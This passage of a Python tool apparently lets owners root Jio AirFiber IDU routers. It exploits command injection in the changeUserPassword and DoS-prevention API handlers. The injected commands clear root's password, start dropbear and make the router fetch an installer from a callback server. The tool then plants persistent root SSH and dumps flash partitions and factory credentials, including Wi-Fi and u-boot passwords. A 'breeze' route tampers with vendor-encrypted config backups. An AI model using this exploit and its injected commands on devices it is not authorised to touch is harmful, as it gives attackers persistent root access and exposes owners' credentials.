    return (release + (0,) * (width - len(release))
            >= floor + (0,) * (width - len(floor)))


def _supported_release(release: tuple, family: str | None = None) -> bool:
    cutoff = PASSWORD_CUTOFF.get(family, DEFAULT_CUTOFF)
    return (release[:len(cutoff)] < cutoff
            or (release[:len(cutoff)] == cutoff
                and not any(release[len(cutoff):])))


def check(api: Api) -> Verdict:
    """Decide whether a unit can be unlocked — WITHOUT changing anything.

    A read-only probe: the firmware release sets the expectation for the
    changeUserPassword handler (the vulnerable window differs by family — see
    PASSWORD_CUTOFF, PASSWORD_FLOOR and PASSWORD_FIXED), but the version is
    only a compatibility hint. `unlock` confirms it at runtime by probing for
    password history before it sends a payload.

    The DoS route is version-independent: `getDosPreventions` is called as a
    presence probe, and its answer is what `dos_available` records.
    """
    model = api.device.model if api.device else "?"
    version = firmware_version(api)
    release = _release(version)
    family = api.device.family if api.device else None
    cutoff = PASSWORD_CUTOFF.get(family, DEFAULT_CUTOFF)
    label = f"R{'.'.join(str(part) for part in cutoff)}"
    floor = PASSWORD_FLOOR.get(family)
    confirmed = PASSWORD_CONFIRMED.get(family)
    fixed = PASSWORD_FIXED.get(family)
    floor_label = f"R{'.'.join(str(part) for part in floor)}" if floor else "?"
    confirmed_label = (f"R{'.'.join(str(part) for part in confirmed)}"
                       if confirmed else "?")
    fixed_label = f"R{'.'.join(str(part) for part in fixed)}" if fixed else "?"

    evidence = [f"firmware {version or 'unknown'}"]
    vectors = []
    method_closed = False
    test_required = False
    dos_available = False
    dos_unknown = False

    if release is None:
        vectors.append(PasswordVector.name)
        evidence.append("unrecognised version string; test the API with unlock")
        test_required = True
    elif floor and not _at_least(release, floor):
        method_closed = True
        evidence.append(
            f"release < {floor_label} on {family} boards: this build predates "
            "the password-history shell-out (an R2.0.18.2 rootfs was checked), "
            "so changeUserPassword is not injectable")
    elif fixed and _at_least(release, fixed):
        method_closed = True
        evidence.append(
            f"release >= {fixed_label} on {family} boards: the handler uses "
            "luci.sys.user.setpasswd, so changeUserPassword is not injectable")
    elif confirmed and not _at_least(release, confirmed):
        vectors.append(PasswordVector.name)
        evidence.append(
            f"release {version} is between {floor_label} and {confirmed_label}: "
            "the password-history feature landed in this window; test the API "
            "with unlock")
        test_required = True
    elif _supported_release(release, family):
        vectors.append(PasswordVector.name)
        evidence.append(
            f"release <= {label} on {family or 'unknown'} boards: "
            "changeUserPassword is injectable")
    else:
        vectors.append(PasswordVector.name)
        evidence.append(
            f"release > {label} on {family or 'unknown'} boards: test the API "
            "with unlock")
        test_required = True

    # The DoS setters ship alongside the read-only getter, and the field they
    # copy has no length cap. This probe only reads: presence is the signal,
    # and `unlock` is what confirms the setter actually executes.
    try:
        dos = api.call("getDosPreventions")
    except IduError as problem:
        # A failed probe says nothing about the route. Keep the password
        # verdict, and let unlock try the DoS vector blind.
        dos_unknown = True
        evidence.append(f"DoS probe failed ({problem}); route untested")
    else:
        if Api._ok(dos):
            vectors.append(DosPreventionVector.name)
            dos_available = True
            evidence.append("getDosPreventions present -> DoS setters registered")
        else:
            evidence.append("DoS module absent")

    return Verdict(model=model, firmware=version, vectors=vectors,
                   evidence=evidence, test_required=test_required,
                   method_closed=method_closed, dos_available=dos_available,
                   dos_unknown=dos_unknown)


def _shell_for(key: str | None, host: str) -> Shell:
    """The key if one was given, otherwise the passwordless root session.

    With no key installed, `passwd -d root` means sshd accepts an empty password,
    so this still works — but only where `expect` is available (macOS/Linux). On
    Windows, pass --key to automate this.
    """
    if key:
        if not os.path.exists(key):
            raise IduError(f"no SSH key at {key} — create one, or drop --key")
        return Shell(host, key=key)
    return Shell(host, password="")


def _ssh_hint(key: str | None, host: str) -> str:
    if key:
        return f"ssh -i {key} -o IdentitiesOnly=yes root@{host}"
    return f"ssh root@{host}   (no password, just press Enter)"


def unlock(api: Api, key_path: str | None, password: str, port: int = 80,
           patience: int = 900, hint: bool = True,
           address_override: str | None = None,
           verdict: Verdict | None = None, force: bool = False) -> None:
    """Exploit the API to gain root SSH.

    Two routes are tried in order: the `changeUserPassword` shell-out, then the
    `setDosPreventions` field. The firmware version is only a hint; the
    password-history probe inside the first vector is authoritative, and the
    DoS route is live where the password route is patched. A new unlock installs
    a persistent SSH startup script and clears root's password whether or not a
    key is supplied. Existing reachable root SSH is left as found; its
    persistence is not checked.
    """
    # An already-unlocked unit needs no exploit. A unit set up through UART can
    # still be backed up even when this firmware is outside the vulnerable
    # window, and the wrappers run `unlock` before `backup`.
    shell = _shell_for(key_path, api.host)
    if shell.alive():
        print("[+] Root SSH enabled")
        if hint:
            print(f"    {_ssh_hint(key_path, api.host)}")
        return

    if verdict and verdict.method_closed and not force \
            and not verdict.dos_available and not verdict.dos_unknown:
        detail = (verdict.evidence[0] if verdict.evidence
                  else "both injection routes are unavailable on this firmware")
        raise UnsupportedFirmware(
            "this firmware cannot be unlocked over the web API:\n"
            f"    {detail}\n"
            "    Nothing was changed. If the web UI still offers Backup and\n"
            "    Restore, use the offline breeze method:\n"
            f"      {BREEZE_GUIDE}\n"
            "      ./flash.sh breeze <config-backup>\n"
            "    Otherwise the u-boot/UART console is the fallback.\n"
            "    Pass --force to send the payloads anyway.")

    pubkey = None
    if key_path:
        pub_path = key_path + ".pub"
        if not os.path.exists(pub_path):
            raise IduError(
                f"no public key at {pub_path}\n"
                "    Create one (ssh-keygen -t rsa -b 2048 -f PATH), or drop --key\n"
                "    to leave root passwordless instead.")
        # A legacy-encoded key comment must not fail the unlock.
        with open(pub_path, encoding="utf-8", errors="replace") as handle:
            pubkey = handle.read().strip()

        # errors="replace" can only corrupt the comment: a replaced byte in
        # the base64 key material would install a key that cannot authenticate.
        fields = pubkey.split()
        try:
            if len(fields) < 2:
                raise ValueError("not a public key line")
            base64.b64decode(fields[1], validate=True)
        except ValueError as problem:
            raise IduError(
                f"public key at {pub_path} has invalid key material\n"
                "    Check the file is a valid OpenSSH public key.") from problem

    address = callback_address(api.host, address_override)
    script = installer_script(address, pubkey)
    vectors: list[Vector] = []
    if not verdict or not verdict.method_closed or force:
        vectors.append(PasswordVector(force=force))
    if not verdict or verdict.dos_available or verdict.dos_unknown:
        vectors.append(DosPreventionVector())
    total = len(vectors)

    print("[*] Unlocking...")
    if hint:
        print(f"[*] Callback: http://{address}:{port}/ "
              "(the router fetches the installer here)")
    with Callback(script, port=port) as beacon:
        for number, vector in enumerate(vectors, start=1):
            seen = len(beacon.hits)
            try:
                with api.session("admin", password, patience):
                    vector.execute(api, address)
            except UnsupportedFirmware as problem:
                # A later vector can still apply — the DoS route outlives the
                # password route — so only a refusal from the last vector ends
                # the run.
                if number == total:
                    raise
                print(f"    Method {number}/{total}: not available")
                if VERBOSE:
                    print(f"      {problem}")
                continue
            except IduError as problem:
                print(f"    Method {number}/{total}: failed")
                if VERBOSE:
                    print(f"      {problem}")
                # The payload can land even when the RPC that carried it errors
                # out (a timeout, for example). If root SSH answers, fall
                # through to the success path instead of trying another vector.
                if not shell.alive():
                    continue
                print(f"    Method {number}/{total}: root SSH answered anyway")

            try:
                shell.wait(60, "the router")
            except IduError:
                if len(beacon.hits) > seen:
                    raise IduError(
                        "the installer ran but sshd never came up. Last beacon:\n"
                        f"    {beacon.hits[-1].replace(chr(10), chr(10) + '    ')}")

                # If the HTTP callback failed (e.g. firewall or client isolation),
                # attempt direct in-band execution to enable dropbear directly.
                print(f"    Method {number}/{total}: callback was not received. "
                      "Attempting direct command injection...")
                bootstrap_shell = None
                try:
                    with api.session("admin", password, patience):
                        guest = api.guest_record()
                        api.set_password(guest["recordId"], Injector().encode("passwd -d root"))
                        time.sleep(1)
                        api.set_password(guest["recordId"], Injector().encode("dropbear -R -p 22"))
                    bootstrap_shell = Shell(api.host, password="")
                    bootstrap_shell.wait(15, "the router")
                except Exception as problem:
                    detail = str(problem)
                    if password:
                        detail = detail.replace(password, "[redacted]")
                    print(f"    Direct fallback failed ({type(problem).__name__}): "
                          f"{detail}", file=sys.stderr)

                if bootstrap_shell is None or not bootstrap_shell.alive():
                    print(f"    Method {number}/{total}: failed (the router accepted "
                          f"the payloads but never fetched http://{address}:{port}/)")
                    continue

                # Direct command injection succeeded! Configure keys and persistence via SSH.
                print("[*] Direct injection succeeded, configuring SSH persistence...")
                persist_cmd = (
                    "passwd -d root; "
                    "cat > /etc/init.d/idu-ssh <<'INIT'\n"
                    "#!/bin/sh /etc/rc.common\n"
                    "START=99\nSTOP=01\n"
                    "start() { dropbear -R -p 0.0.0.0:22 >/dev/null 2>&1; return 0; }\n"
                    "stop()  { killall dropbear >/dev/null 2>&1; return 0; }\n"
                    "reload() { start; }\n"
                    "INIT\n"
                    "chmod +x /etc/init.d/idu-ssh; "
                    "ln -sf ../init.d/idu-ssh /etc/rc.d/S99idu-ssh; "
                    "ln -sf ../init.d/idu-ssh /etc/rc.d/K01idu-ssh"
                )
                if pubkey:
                    persist_cmd += (
                        f"; mkdir -p /root/.ssh /etc/dropbear; "
                        f"echo {shlex.quote(pubkey.strip())} >> /root/.ssh/authorized_keys; "
                        f"echo {shlex.quote(pubkey.strip())} >> /etc/dropbear/authorized_keys; "
                        f"chmod 600 /root/.ssh/authorized_keys /etc/dropbear/authorized_keys; "
                        f"chmod 700 /root/.ssh"
                    )
                result = bootstrap_shell._exec(
                    ["ssh"] + bootstrap_shell._opts()
                    + [f"{bootstrap_shell.user}@{bootstrap_shell.host}", persist_cmd],
                    timeout=60)
                if result.returncode != 0:
                    raise IduError("could not configure SSH persistence: "
                                    f"{result.stderr.strip()[:200]}")
                if key_path and not shell.alive():
                    raise IduError("SSH persistence was installed, but the supplied key "
                                    "could not authenticate")

            print(f"    Method {number}/{total}: success")
            print("[+] Root SSH enabled")
            if hint:
                print(f"    {_ssh_hint(key_path, api.host)}")
            if len(beacon.hits) > seen:
                print("[*] Router reported:")
                print("    " + beacon.hits[-1].replace("\n", "\n    "))
            print("[+] SSH persistence enabled")
            return

    raise IduError(
        "the changeUserPassword method did not land:\n"
        "    If the payloads were accepted, the router either did not execute\n"
        "    them or could not reach this computer. Test the callback from\n"
        f"    another device on the router's network: http://{address}:{port}/\n"
        "    If that times out, a firewall is blocking it (on Windows, allow\n"
        "    python on Private networks). If the address is wrong (VPN or\n"
        "    multiple interfaces), pass --address with this computer's LAN\n"
        "    address.\n"
        "    If the API itself is fixed or the probe found no history, use the\n"
        "    offline breeze method:\n"
        f"      {BREEZE_GUIDE}\n"
        "      ./flash.sh breeze <config-backup>\n"
        "    The u-boot/UART console is the last fallback.")


# --------------------------------------------------------------------------- #
# backup: credentials + partition images
# --------------------------------------------------------------------------- #
@dataclasses.dataclass
class Partition:
    device: str
    size: int
    name: str

    @property
    def filename(self) -> str:
        safe = "".join(c if c.isalnum() or c in "-_." else "_" for c in self.name)
        return f"{self.device}_{safe}.bin"


def parse_mtd(text: str) -> list[Partition]:
    """Parse /proc/mtd, e.g. `mtd7: 00200000 00020000 "MFG"`."""
    found = []
    for line in text.splitlines():
        if ":" not in line:
            continue
        device, rest = line.split(":", 1)
        if not device.startswith("mtd"):
            continue
        fields = rest.split()
        if len(fields) < 2:
            continue
        name = fields[-1].strip('"') if len(fields) >= 3 else fields[1]
        found.append(Partition(device.strip(), int(fields[0], 16), name))
    return found


def read_partitions(shell: Shell) -> list[Partition]:
    return parse_mtd(shell.run("cat /proc/mtd"))


# --------------------------------------------------------------------------- #
# MFG partition: two layouts ship in this family
# --------------------------------------------------------------------------- #
#   Skyworth (JIDU6701)  plain `KEY=VALUE` lines
#   Sercomm  (JIDU6401)  "mfg.data" magic, a u32 slot count, then fixed
#                        32-byte slots starting at 0x40
MFG_SLOT_BYTES = 32
MFG_TABLE_OFFSET = 0x40
MFG_MAX_SLOTS = 128

# names we can assign with confidence in the slot layout
SLOT_MODEL = re.compile(r"^JIDU\d{4}$")
SLOT_SERIAL = re.compile(r"^RS[A-Z0-9]{10,}$")
SLOT_SSID = re.compile(r"^(AirFiber|Jio)[\w.-]*$")


# --------------------------------------------------------------------------- #
#   Telpa  (JIDU6801)   the values are packed with no separators whatsoever, so
#                       they are located by width, anchored on the serial
# --------------------------------------------------------------------------- #
TELPA_SERIAL = re.compile(rb"R[ST][A-Z0-9]{13}")
TELPA_SERIAL_BYTES = 15
TELPA_SSID_BYTES = 15
TELPA_KEY_BYTES = 16


def _telpa_text(blob: bytes, start: int, length: int) -> str:
    chunk = blob[start:start + length]
    text = chunk.decode("latin-1").strip()
    return text if text and all(32 <= ord(c) < 127 for c in text) else ""


def _parse_telpa_record(blob: bytes) -> dict:
    """Telpa packs the record without separators: `G`01234567` then serial, SSID
    and key back to back. Anchoring on the serial (a stable 15-byte shape) rather
    than a fixed offset keeps it correct if the leading field changes length.
    """
    match = TELPA_SERIAL.search(blob)
    if not match:
        return {}
    data = {"sn": match.group().decode()}
    ssid = _telpa_text(blob, match.end(), TELPA_SSID_BYTES)
    if ssid:
        data["WiFi-SSID"] = ssid
        key = _telpa_text(blob, match.end() + TELPA_SSID_BYTES, TELPA_KEY_BYTES)
        if 8 <= len(key) <= 63:
            data["WiFi-Password"] = key
    model = re.search(rb"JIDU\d{4}", blob)
    if model:
        data["device_model"] = model.group().decode()
    return data


def parse_mfg_blob(blob: bytes) -> dict:
    """Parse an MFG partition image in any of the layouts this family ships.

    Last resort for anything unreadable: some units (a 6101 on R3.2.3, for one)
    keep nothing structured in this partition, but the model string survives
    elsewhere in the flash as plain text — 8-bit or wide. Better to name the unit
    than to say nothing at all.
    """
    data = _parse_mfg_blob(blob)
    if not data.get("device_model"):
        model = _scan_for_model(blob)
        if model:
            data["device_model"] = model
    return data


def _parse_mfg_blob(blob: bytes) -> dict:
    """Parse an MFG partition image in any of the layouts this family ships.

    Unmapped slots are kept as `mfg_slot_N` so nothing is silently dropped —
    the vendor table has no field names, so guessing beyond the obvious ones
    would be worse than labelling them by position.
    """
    data: dict = {}
    # The KEY=VALUE text sits inside a larger binary blob, so look for the pairs
    # anywhere rather than anchoring to line starts.
    text = blob.decode("latin-1")
    for match in re.finditer(r"([A-Za-z0-9_.-]{2,40})=([^\x00\r\n]{0,200})", text):
        data.setdefault(match.group(1), match.group(2))
    if "WiFi-SSID" in data or "device_model" in data:
        return {k: v for k, v in data.items() if v}

    # The same table also arrives byte-widened: every byte stored as a UTF-16
    # code unit behind a BOM. That is an artefact of how a dump was exported,
    # not something the device writes, but it is the only form some dumps come
    # in — and read as 8-bit it yields nothing, because every character is
    # followed by a NUL. Offsets double in that form, so scale them.
    if blob.startswith(b"\xff\xfe"):
        wide, base = True, 2
    elif blob.startswith(b"mfg.data"):
        wide, base = False, 0
    else:
        return _parse_telpa_record(blob)

    scale = 2 if wide else 1
    magic = "mfg.data".encode("utf-16-le") if wide else b"mfg.data"
    if blob[base:base + len(magic)] != magic:
        return _parse_telpa_record(blob)

    count = int.from_bytes(blob[base + 8 * scale:base + 8 * scale + 4], "little")
    table = base + MFG_TABLE_OFFSET * scale
    stride = MFG_SLOT_BYTES * scale

    slots = []
    for index in range(min(count, MFG_MAX_SLOTS)):
        raw = blob[table + index * stride:table + (index + 1) * stride]
        if wide:
            value = raw.decode("utf-16-le", "ignore").split("\x00", 1)[0]
            value = value.replace("\uffff", "").strip()
            slots.append(value)          # erased flash reads as U+FFFF, handled above
            continue
        raw = raw.split(b"\x00", 1)[0]
        if not raw or not raw.strip(b"\xff"):        # empty or erased flash
            slots.append("")
            continue
        value = raw.decode("latin-1").strip()
        slots.append(value if all(32 <= ord(c) < 127 for c in value) else "")

    ssid_index = None
    for index, value in enumerate(slots):
        if not value:
            continue
        if SLOT_MODEL.match(value):
            data["device_model"] = value
        elif SLOT_SERIAL.match(value):
            data.setdefault("sn", value)
        elif SLOT_SSID.match(value) and "WiFi-SSID" not in data:
            data["WiFi-SSID"] = value
            ssid_index = index
        else:
            data[f"mfg_slot_{index}"] = value

    # The Wi-Fi key is the slot immediately after the SSID. Confirmed against a
    # real 6401 — the value it yields is that unit's actual Wi-Fi password — and
    # it mirrors the 6701, where WiFi-SSID and WiFi-Password sit adjacent.
    if ssid_index is not None and ssid_index + 1 < len(slots):
        key = slots[ssid_index + 1]
        if 8 <= len(key) <= 63:
            data["WiFi-Password"] = key
            data.pop(f"mfg_slot_{ssid_index + 1}", None)
    return data


def _scan_for_model(blob: bytes) -> str | None:
    """The `JIDU####` model string, in whichever encoding it was written.

    Two bytes patterns rather than two encodings of one pattern: in the wide form
    the digits are wide too, so the pattern has to be written out in bytes —
    encoding a regex string would interleave its metacharacters with NULs.
    """
    match = re.search(rb"JIDU\d{4}", blob)
    if match:
        return match.group().decode("ascii")
    match = re.search(rb"J\x00I\x00D\x00U\x00(?:\d\x00){4}", blob)
    if match:
        return match.group().decode("utf-16-le")
    return None


def human_size(count: int) -> str:
    """Bytes as something a person reads at a glance."""
    size = float(count)
    for unit in ("B", "KB", "MB", "GB"):
        if size < 1024 or unit == "GB":
            return f"{size:.0f} {unit}" if unit == "B" else f"{size:.1f} {unit}"
        size /= 1024
    return f"{size:.1f} GB"


def read_model_and_serial(shell: Shell) -> tuple:
    model = shell.run("cat /tmp/deviceModel 2>/dev/null", check=False).strip()
    serial = shell.run("cat /tmp/deviceSerial 2>/dev/null", check=False).strip()
    return model, serial


NAMED_FACTORY_FIELDS = (
    "WiFi-SSID", "WiFi-Password", "WiFi5-Password", "WiFi5-SSID",
    "uboot_user_name", "uboot_user_password",
    "web_user_name", "web_user_password", "acs_pre_password",
    "sn", "mac", "OUI", "hardware_version", "secure_boot", "factory_mode",
)


def backup(shell: Shell, outdir: str, include_full_chip: bool = False) -> str:
    parts = read_partitions(shell)
    # the partition is "MFG" on Skyworth/Sercomm and "mfg" on Telpa units
    mfg = next((p for p in parts if p.name.lower() == "mfg"), None)
    if mfg is None:
        raise IduError("no MFG partition in /proc/mtd — cannot read the factory block. "
                        "Saw: " + ", ".join(p.name for p in parts))

    os.makedirs(outdir, exist_ok=True)
    # Grab the factory block first: it names the output folder and holds the
    # credentials, and its layout differs by vendor (see parse_mfg_blob).
    staged = os.path.join(outdir, f".{mfg.filename}.part")
    shell.fetch(f"/dev/{mfg.device}", staged)
    with open(staged, "rb") as handle:
        factory = parse_mfg_blob(handle.read())

    model, serial = read_model_and_serial(shell)
    if model:
        factory.setdefault("device_model", model)
    if serial:
        factory.setdefault("sn", serial)

    # fall back to model-serial so a unit we cannot parse is still identifiable
    label = (factory.get("WiFi-SSID")
             or "-".join(x for x in (model, serial) if x)
             or "unknown-ssid")
    root = os.path.join(outdir, label)
    images = os.path.join(root, "backup")
    os.makedirs(images, exist_ok=True)

    slots = sorted(k for k in factory if k.startswith("mfg_slot_"))
    with open(os.path.join(root, "credentials.txt"), "w") as handle:
        handle.write(f"# {factory.get('device_model', '?')} factory data (MFG partition)\n")
        for key in NAMED_FACTORY_FIELDS:
            handle.write(f"{key:20s} = {factory.get(key, '')}\n")
        if slots:
            handle.write("# the vendor table has no field names for these; kept by\n"
                         "# position rather than guessed at\n")
            for key in slots:
                handle.write(f"{key:20s} = {factory.get(key, '')}\n")

    with open(os.path.join(root, "uboot_credentials.env"), "w") as handle:
        handle.write(f"UBOOT_USERNAME={factory.get('uboot_user_name', '')}\n")
        handle.write(f"UBOOT_PASSWORD={factory.get('uboot_user_password', '')}\n")

    with open(os.path.join(root, "partitions.txt"), "w") as handle:
        handle.write(shell.run("cat /proc/mtd"))
    with open(os.path.join(root, "uboot_env.txt"), "w") as handle:
        handle.write("### fw_printenv\n" + shell.run("fw_printenv 2>&1", check=False))
        handle.write("\n### fw_printenv -c /etc/jio.config\n"
                     + shell.run("fw_printenv -c /etc/jio.config 2>&1", check=False))
    with open(os.path.join(root, "factory_env.txt"), "w") as handle:
        handle.write(shell.run("strings /dev/mtd7 2>/dev/null", check=False))
    # The live interface MACs are the only usable MAC source on batches whose
    # u-boot-env has no mac= entry (the Dec 2024 6101 batch): their MFG is not
    # readable as text and Factory holds only the MediaTek placeholder. Capture
    # them while stock still runs, so they can be restored after a flash. Write
    # the snapshot only when the capture returned real MAC lines, so a failed
    # read never replaces a good snapshot from an earlier run.
    mac_capture = shell.run(
        "for i in /sys/class/net/*; do echo \"$(basename \"$i\") $(cat \"$i/address\")\"; done",
        check=False)
    if re.search(r"(?im)^\S+ ([0-9a-f]{2}:){5}[0-9a-f]{2}\s*$", mac_capture):
        with open(os.path.join(root, "macs.txt"), "w") as handle:
            handle.write("# live interface MACs, read from the running stock firmware\n")
            handle.write(mac_capture)
    else:
        print("[!] could not read the live interface MACs - on a batch with no "
              "mac= in u-boot-env, this backup then holds no MAC record")
    if slots or not factory.get("WiFi-SSID"):
        print("[!] MFG layout: positional table, not KEY=VALUE — "
              f"named what could be identified, kept {len(slots)} slot(s) as-is")

    print(f"[*] Backing up {len(parts)} partitions...")
    for part in parts:
        if part.device == "mtd0" and not include_full_chip:
            print(f"    {part.name} skipped (pass --full-chip to include)")
            continue
        target = os.path.join(images, part.filename)
        print(f"    {part.name:<14} {human_size(part.size)}")
        if part.device == mfg.device:
            os.replace(staged, target)          # already fetched, just file it
            continue
        shell.fetch(f"/dev/{part.device}", target)
    print(f"[+] Backup saved: {root}")
    return root


# --------------------------------------------------------------------------- #
# offline config-backup route ("breeze")
# --------------------------------------------------------------------------- #
# The stock web UI can export an encrypted configuration backup, and it can
# restore one. That is enough to get root SSH without the web API, on builds
# where changeUserPassword is not injectable (R2.0.19.0 and older). The steps
# mirror the community breeze.sh:
#
#   1. decrypt the backup with the vendor's fixed passphrase;
#   2. set a root password hash (or install an authorized key);
#   3. arrange for Dropbear to start from hooks the firmware already runs, and on
#      boot (Dual WAN is not required — the stock UI often refuses to enable it);
#   4. repack and re-encrypt it as a file the stock UI will restore.
#
# Everything here is local. No router session, no network, no port 80.

def _openssl(args: list, data: str | None = None) -> subprocess.CompletedProcess:
    if shutil.which("openssl") is None:
        raise IduError(
            "`openssl` is not installed, or not on PATH.\n"
            "    Ubuntu: sudo apt install openssl (macOS usually ships it).\n"
            "    Windows: run this command inside WSL.")
    return subprocess.run(["openssl"] + args, input=data,
                          capture_output=True, text=True)


def _decrypt_backup(source: str, target: str) -> None:
    result = _openssl(["enc", "-pbkdf2", "-d", "-aes256", "-k", STOCK_BACKUP_KEY,
                       "-in", source, "-out", target])
    if result.returncode != 0:
        detail = (result.stderr or result.stdout).strip().splitlines()
        hint = detail[-1] if detail else "openssl could not decrypt it"
        raise IduError(
            f"could not decrypt {source}:\n    {hint}\n"
            "    Use the configuration backup downloaded from\n"
            "    Administration -> Management -> Backup Settings. A firmware image or\n"
            "    a partition dump is not encrypted with the stock key.")


def _encrypt_backup(source: str, target: str) -> None:
    result = _openssl(["enc", "-pbkdf2", "-e", "-aes256", "-k", STOCK_BACKUP_KEY,
                       "-in", source, "-out", target])
    if result.returncode != 0:
        detail = (result.stderr or result.stdout).strip().splitlines()
        hint = detail[-1] if detail else "openssl failed"
        raise IduError(f"could not re-encrypt the backup:\n    {hint}")


def _safe_extract(archive: tarfile.TarFile, destination: str) -> None:
    """Extract without allowing an entry to escape the destination.

    A vendor backup can contain symlinks (``/etc/resolv.conf`` is a common one),
    so they are allowed — but a later entry may not be written through one.
    """
    base = os.path.realpath(destination)
    links = set()
    members = []
    for member in archive.getmembers():
        base_name = os.path.basename(member.name)
        if base_name.startswith("._") or base_name == ".DS_Store":
            continue  # macOS metadata, not part of the router config
        members.append(member)
        name = os.path.normpath(member.name.replace("\\", "/"))
        if name.startswith("..") or os.path.isabs(name):
            raise IduError(f"backup archive contains an unsafe path: {member.name}")
        target = os.path.realpath(os.path.join(destination, name))
        if target != base and not target.startswith(base + os.sep):
            raise IduError(f"backup archive contains an unsafe path: {member.name}")
        parent = os.path.dirname(name)
        while parent and parent != ".":
            if parent in links:
                raise IduError(
                    f"backup archive writes through a symlink: {member.name}")
            parent = os.path.dirname(parent)
        if member.issym():
            links.add(name)
    archive.extractall(destination, members=members)


def _backup_path(root: str, relative: str) -> str | None:
    """Find a path in an extracted backup, tolerating a wrapped top directory."""
    direct = os.path.join(root, *relative.split("/"))
    if os.path.lexists(direct):
        return direct
    for base, _dirs, files in os.walk(root):
        for name in files:
            candidate = os.path.join(base, name)
            tail = os.path.relpath(candidate, root).replace(os.sep, "/")
            if tail.endswith("/" + relative) or tail == relative:
                return candidate
    return None


def _write_text(path: str, text: str, mode: int = 0o644) -> None:
    os.makedirs(os.path.dirname(path), exist_ok=True)
    if os.path.exists(path):
        mode = os.stat(path).st_mode & 0o7777
    with open(path, "w", encoding="utf-8", newline="") as handle:
        handle.write(text)
    os.chmod(path, mode)


def _root_hash(password: str, salt: str) -> str:
    if len(password) < PASSWORD_MIN:
        raise IduError(f"the root password must be at least {PASSWORD_MIN} characters")
    if any(character in password for character in "\r\n"):
        raise IduError("the root password cannot contain a newline")
    if not re.fullmatch(r"[./0-9A-Za-z]{1,8}", salt):
        raise IduError("the salt must be 1-8 characters from [./0-9A-Za-z]")
    # -stdin keeps the password out of the process list.
    result = _openssl(["passwd", "-1", "-salt", salt, "-stdin"], data=password + "\n")
    value = result.stdout.strip()
    if result.returncode != 0 or not re.fullmatch(r"\$1\$[^:\s]+", value):
        detail = (result.stderr or result.stdout).strip().splitlines()
        raise IduError("openssl could not hash the root password"
                       + (f": {detail[-1]}" if detail else ""))
    return value


def _set_root_hash(shadow: str, password_hash: str) -> None:
    with open(shadow, encoding="utf-8", errors="surrogateescape") as handle:
        lines = handle.readlines()
    for index, line in enumerate(lines):
        if line.startswith("root:"):
            fields = line.rstrip("\n").split(":")
            fields[1] = password_hash
            lines[index] = ":".join(fields) + "\n"
            break
    else:
        raise IduError("the backup's etc/shadow has no root entry")
    _write_text(shadow, "".join(lines), 0o600)


def _public_key(path: str) -> str:
    candidate = path if path.endswith(".pub") else path + ".pub"
    if not os.path.exists(candidate):
        candidate = path
    if not os.path.exists(candidate):
        raise IduError(f"no public key found for {path} (looked for {path}.pub)")
    with open(candidate, encoding="utf-8") as handle:
        text = handle.read().strip()
    if not re.match(r"^(ssh-(rsa|ed25519)|ecdsa-sha2-|sk-(ssh|ecdsa)-)", text):
        raise IduError(f"{candidate} does not look like an SSH public key")
    return text


def _install_key(root: str, public_key: str) -> None:
    for relative in ("etc/dropbear/authorized_keys", "root/.ssh/authorized_keys"):
        target = os.path.join(root, *relative.split("/"))
        existing = ""
        if os.path.exists(target):
            with open(target, encoding="utf-8") as handle:
                existing = handle.read()
        lines = [line for line in existing.splitlines() if line.strip()]
        if public_key not in lines:
            lines.append(public_key)
        _write_text(target, "\n".join(lines) + "\n", 0o600)
        os.chmod(os.path.dirname(target), 0o700)


def _append_line(path: str, line: str) -> None:
    existing = ""
    if os.path.exists(path):
        with open(path, encoding="utf-8", errors="surrogateescape") as handle:
            existing = handle.read()
    if line in existing.splitlines():
        return
    if existing and not existing.endswith("\n"):
        existing += "\n"
    _write_text(path, existing + line + "\n", 0o755)


def _insert_before_exit(path: str, line: str) -> None:
    """Add a line to a shell file, ahead of its trailing ``exit 0``."""
    existing = ""
    if os.path.exists(path):
        with open(path, encoding="utf-8", errors="surrogateescape") as handle:
            existing = handle.read()
    if line in existing.splitlines():
        return
    lines = existing.splitlines()
    for index in range(len(lines) - 1, -1, -1):
        if lines[index].strip() == "exit 0":
            lines.insert(index, line)
            break
    else:
        lines.append(line)
    _write_text(path, "\n".join(lines) + "\n", 0o755)


def _hook_path(root: str, relative: str) -> str:
    """A startup-hook destination that cannot escape the extracted backup.

    ``_safe_extract`` allows symlink entries (vendor backups carry a few), but
    writing through one would land outside the extraction tree, so every hook
    destination is rejected outright when it is a symlink.
    """
    base = os.path.realpath(root)
    path = os.path.join(root, *relative.split("/"))
    if os.path.islink(path):
        raise IduError(f"backup hook path is a symlink: {relative}")
    real = os.path.realpath(path)
    if real != base and not real.startswith(base + os.sep):
        raise IduError(f"backup hook path escapes the archive: {relative}")
    os.makedirs(os.path.dirname(path), exist_ok=True)
    return path


def _install_start_hooks(root: str) -> None:
    """Arrange for Dropbear to start without the web UI.

    ``mwan3.user`` only runs while Dual WAN is on, and the stock UI often refuses
    to turn Dual WAN on: ``/sbin/jiodualwan.sh`` gates it on the IDU mode
    (``mod``/``ont``/``odu``), on EoGre being off, and on the model, and exits 1
    otherwise, so the toggle silently does not save. The restore therefore has
    to bring SSH up on its own:

    - ``/etc/rc.local`` runs on every boot (``init.d/done`` shells it out), and
      the vendor's own keep list carries it through a config backup;
    - ``/etc/firewall.user`` is the ``include`` fw3 runs on every firewall
      start, when the firmware's ``/etc/config/firewall`` points at it;
    - ``/etc/mwan3.user`` stays as the last resort, for builds where Dual WAN
      does work.
    """
    _insert_before_exit(_hook_path(root, "etc/rc.local"), DROPBEAR_START)

    firewall_config = _backup_path(root, "etc/config/firewall")
    if firewall_config is not None:
        with open(firewall_config, encoding="utf-8",
                  errors="surrogateescape") as handle:
            includes_it = "firewall.user" in handle.read()
        if includes_it:
            _append_line(_hook_path(root, "etc/firewall.user"),
                         DROPBEAR_START)

    _append_line(_hook_path(root, "etc/mwan3.user"), DROPBEAR_START)


def _as_root(member: tarfile.TarInfo) -> tarfile.TarInfo:
    """Give every entry to root.

    ``sysupgrade -r`` restores with ``tar -C / -xzf`` as root, so the archive's
    owner is what the router ends up with. Repacking on a laptop would otherwise
    hand /etc/shadow, /root/.ssh and the init scripts to an unrelated uid.
    """
    member.uid = 0
    member.gid = 0
    member.uname = "root"
    member.gname = "root"
    return member


def _ask_root_password() -> str:
    first = getpass.getpass("New root password: ")
    second = getpass.getpass("Repeat: ")
    if first != second:
        raise IduError("the passwords do not match")
    if len(first) < PASSWORD_MIN:
        raise IduError(f"the root password must be at least {PASSWORD_MIN} characters")
    return first


def breeze(source: str, out: str | None = None, root_password: str | None = None,
           key: str | None = None, salt: str | None = None,
